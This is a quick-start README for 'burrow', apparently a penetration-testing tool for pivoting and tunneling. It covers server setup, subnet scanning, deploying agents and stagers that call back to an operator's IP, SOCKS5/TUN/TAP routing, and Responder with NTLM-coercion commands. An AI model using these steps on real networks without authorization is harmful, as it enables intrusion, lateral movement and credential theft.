# Quick Start

## Build

```bash
git clone https://github.com/loudmumble/burrow.git
cd burrow
make build          # all platforms
# or
make build-local    # current platform only
```

Binaries land in `build/`.

## 1. Start the Server

```bash
sudo ./build/burrow server --listen 0.0.0.0:11601 --tui
```

On first run (when not in `--tui` mode), the server generates a TLS certificate and prints its 4-byte short fingerprint and API token:

```
[*] Fingerprint: AB:CD:EF:01
[*] Burrow server listening on 0.0.0.0:11601 (raw)
```

By default, the server starts with TLS — clients connect by pinning the server fingerprint (`--fp`). To require mutual TLS client certificates immediately at startup, pass `--mtls`; or generate a payload via the WebUI Payload Gen panel (`POST /api/payload/gen`) to lazily upgrade active TLS listeners.

`sudo` is only needed if you plan to use TUN or TAP mode. For SOCKS5-only usage, run without `sudo` on a high port.

## 2. Network Enumeration

> **Note:** `burrow scan` runs from your **local machine** using your machine's network stack. To scan through an agent session, use `burrow session hosts <session-id> --subnet <CIDR> --token <api-token>` or the TUI/WebUI subnet scanner.

```bash
# Quick scan — find live hosts from your local machine
burrow scan -s 10.10.10.0/24

# Scan with service detection
burrow scan -s 10.10.10.0/24 -v

# Target specific ports with versions
burrow scan -s 10.10.10.0/24 -p 22,80,445,3389,5985 -v
```

## 3. Deploy the Agent

**Full agent (supports SOCKS5, TUN, TAP, relays, and all 9 transports):**

```bash
# TLS with 4-byte fingerprint pin
./burrow agent --connect YOUR_IP:11601 --fp AB:CD:EF:01

# Or with standalone mTLS client credentials (when server uses --mtls)
./burrow agent --connect YOUR_IP:11601 --client-cert agent.pem --client-key agent-key.pem --ca ca.pem
```

**Minimal stager (`raw` / `ws` initial access — local port forwards, exec, file transfer, in-memory `upgrade`):**

```bash
# Offline CLI build (start burrow server --mtls to enforce client certs on port 11601,
# or generate via the WebUI Payload Gen panel to upgrade a running listener in place)
./build/burrow payload gen --server YOUR_IP:11601 --os linux --arch amd64

# Run on target — server address, fingerprint, and mTLS certs are XOR-embedded
./burrow-agent-linux-amd64
```

> **Note:** To use SOCKS5, TUN, or TAP (Step 5) from a stager session, either deploy the full `burrow agent` binary or upgrade the stager session in-memory (`U` in TUI / `POST /api/sessions/{id}/upgrade`).

## 4. View Infrastructure

```bash
# See all sessions, recursive relay chains, tunnels, routes, and scan results
burrow topology --api-token <api-token>
```

## 5. Start Using It

**SOCKS5 (fastest to get going):**
- Select the session in the TUI, press `Enter` for detail view
- Press `Ctrl+S` to start SOCKS5 on `127.0.0.1:1080`
- Use with proxychains: `proxychains nmap -sT 10.0.0.0/24`

**Port forward:**
- Press `t` in detail view
- Direction: `local`, Listen: `127.0.0.1:3389`, Remote: `10.0.0.5:3389`
- Connect: `xfreerdp /v:127.0.0.1:3389`

**TUN mode (sudo on your machine only — agent needs NO root):**
- Press `Ctrl+T` — Burrow prompts with pre-filled route (e.g. `10.10.10.0/24`)
- Confirm and hit Enter — TUN starts + route added in one step
- All traffic to that subnet now flows transparently through the agent — no proxychains needed
- Your machine needs root to create the TUN interface. The agent uses a userspace network stack (no root needed).

**TAP mode (sudo on your machine — agent also needs root or CAP_NET_RAW):**
- Press `Ctrl+A` — Burrow prompts for your TAP IP (e.g. `10.10.10.200/24`) and route
- Both are pre-filled from the agent's subnet — verify the IP is unused, hit Enter
- TAP interface created, IP assigned, route added — all in one step
- Run Responder: `sudo responder -I burrow-tap0`
- Coerce to your TAP IP: `nxc smb DC_IP -u user -p pass -M coerce_plus -o L=10.10.10.200`

> **Root requirements:** TUN needs root on your machine (the server) only — the agent uses a userspace netstack. TAP needs root on **both sides**: your machine creates the TAP interface, and the agent opens an AF_PACKET raw socket with promiscuous mode (requires root or CAP_NET_RAW). The agent cannot capture or inject Ethernet frames without this capability. ICMP transport also requires root on the agent.
